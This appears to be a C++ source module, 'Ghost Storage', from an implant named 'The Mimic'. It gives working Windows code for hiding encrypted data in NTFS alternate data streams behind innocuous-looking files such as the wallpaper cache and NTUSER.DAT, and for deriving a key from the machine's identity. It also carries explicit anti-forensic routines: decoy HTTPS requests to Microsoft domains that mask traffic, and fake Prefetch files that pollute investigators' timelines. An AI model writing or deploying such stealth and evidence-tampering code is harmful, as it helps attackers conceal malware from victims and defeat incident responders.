/*
 * The Mimic — Ghost Storage (C++ native)
 * ADS read/write, machine-bound encryption, forensic misdirection.
 */

#include "mimic.h"

namespace Ghost {

// ---- ADS Operations ----

bool WriteADS(const std::string& host, const std::string& stream,
              const uint8_t* data, size_t len) {
    std::string path = host + ":" + stream;
    HANDLE hf = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL,
                             CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return false;
    DWORD written;
    BOOL ok = WriteFile(hf, data, (DWORD)len, &written, NULL);
    CloseHandle(hf);
    return ok && written == len;
}

std::vector<uint8_t> ReadADS(const std::string& host, const std::string& stream) {
    std::string path = host + ":" + stream;
    HANDLE hf = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                             NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return {};

    DWORD size = GetFileSize(hf, NULL);
    if (size == 0 || size == INVALID_FILE_SIZE) { CloseHandle(hf); return {}; }

    std::vector<uint8_t> data(size);
    DWORD bytesRead;
    ReadFile(hf, data.data(), size, &bytesRead, NULL);
    CloseHandle(hf);
    data.resize(bytesRead);
    return data;
}

bool DeleteADS(const std::string& host, const std::string& stream) {
    std::string path = host + ":" + stream;
    HANDLE hf = CreateFileA(path.c_str(), DELETE, 0, NULL,
                             OPEN_EXISTING, FILE_FLAG_DELETE_ON_CLOSE, NULL);
    if (hf == INVALID_HANDLE_VALUE) return false;
    CloseHandle(hf);
    return true;
}

// ---- Machine-Bound Key Derivation ----

std::vector<uint8_t> MachineKey() {
    std::vector<uint8_t> material;

    // Volume serial number
    DWORD serial = 0;
    GetVolumeInformationW(L"C:\\", NULL, 0, &serial, NULL, NULL, NULL, 0);
    material.insert(material.end(), (uint8_t*)&serial, (uint8_t*)&serial + 4);

    // Computer name
    wchar_t compname[256] = {};
    DWORD csize = 256;
    GetComputerNameW(compname, &csize);
    for (DWORD i = 0; i < csize; i++) {
        material.push_back((uint8_t)(compname[i] & 0xFF));
        material.push_back((uint8_t)(compname[i] >> 8));
    }

    // Username
    char* user = getenv("USERNAME");
    if (user) {
        size_t ulen = strlen(user);
        material.insert(material.end(), (uint8_t*)user, (uint8_t*)user + ulen);
    }

    // SHA-256
    BCRYPT_ALG_HANDLE alg;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
    std::vector<uint8_t> hash(32);
    BCryptHash(alg, NULL, 0, material.data(), (ULONG)material.size(), hash.data(), 32);
    BCryptCloseAlgorithmProvider(alg, 0);

    return hash;
}

// ---- XOR Encryption ----

std::vector<uint8_t> XorCrypt(const std::vector<uint8_t>& data,
                               const std::vector<uint8_t>& key) {
    std::vector<uint8_t> out(data.size());
    for (size_t i = 0; i < data.size(); i++)
        out[i] = data[i] ^ key[i % key.size()];
    return out;
}

// ---- Forensic Misdirection ----

void PlantDecoyConnections() {
    const wchar_t* urls[] = {
        L"www.microsoft.com",
        L"login.microsoftonline.com",
        L"graph.microsoft.com",
        L"edge.microsoft.com",
        L"config.edge.skype.com",
    };

    HINTERNET session = WinHttpOpen(L"Mozilla/5.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (!session) return;

    for (int i = 0; i < 3; i++) {
        int idx = GetTickCount() % 5;
        HINTERNET conn = WinHttpConnect(session, urls[idx],
                                         INTERNET_DEFAULT_HTTPS_PORT, 0);
        if (!conn) continue;

        HINTERNET req = WinHttpOpenRequest(conn, L"HEAD", L"/",
            NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
            WINHTTP_FLAG_SECURE);
        if (req) {
            WinHttpSendRequest(req, NULL, 0, NULL, 0, 0, 0);
            WinHttpReceiveResponse(req, NULL);
            WinHttpCloseHandle(req);
        }
        WinHttpCloseHandle(conn);
        Sleep(100 + (GetTickCount() % 400));
    }
    WinHttpCloseHandle(session);
}

void PlantPrefetchNoise(int count) {
    const char* decoys[] = {
        "CHROME.EXE", "MSEDGE.EXE", "TEAMS.EXE",
        "OUTLOOK.EXE", "ONEDRIVE.EXE", "SEARCHUI.EXE",
        "BACKGROUNDTASKHOST.EXE", "RUNTIMEBROKER.EXE",
    };

    char windir[MAX_PATH];
    GetWindowsDirectoryA(windir, MAX_PATH);
    std::string prefetch_dir = std::string(windir) + "\\Prefetch";

    for (int i = 0; i < count; i++) {
        const char* name = decoys[GetTickCount() % 8];
        char hash[9];
        sprintf_s(hash, "%08X", GetTickCount() ^ (i * 0x12345678));
        std::string pf_path = prefetch_dir + "\\" + name + "-" + hash + ".pf";

        HANDLE hf = CreateFileA(pf_path.c_str(), GENERIC_WRITE, 0, NULL,
                                 CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hf != INVALID_HANDLE_VALUE) {
            // MAM\x04 signature + cryptographically random bytes
            uint8_t buf[64] = { 'M','A','M',0x04 };
            BCryptGenRandom(NULL, buf + 4, 60, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
            DWORD bw;
            WriteFile(hf, buf, 64, &bw, NULL);
            CloseHandle(hf);
        }
    }
}

// ---- Host File Finder ----

std::string FindADSHost() {
    char appdata[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata))) {
        // Try known files
        std::string candidates[] = {
            std::string(appdata) + "\\Microsoft\\Windows\\Themes\\TranscodedWallpaper",
            std::string(appdata) + "\\Microsoft\\Vault\\activity.dat",
        };
        for (auto& c : candidates) {
            DWORD attr = GetFileAttributesA(c.c_str());
            if (attr != INVALID_FILE_ATTRIBUTES) return c;
        }
        // Create one
        std::string path = std::string(appdata) + "\\Microsoft\\Vault\\activity.dat";
        HANDLE hf = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL,
                                 OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hf != INVALID_HANDLE_VALUE) { CloseHandle(hf); return path; }
    }

    // Fallback
    char userprofile[MAX_PATH];
    GetEnvironmentVariableA("USERPROFILE", userprofile, MAX_PATH);
    return std::string(userprofile) + "\\NTUSER.DAT";
}

} // namespace Ghost
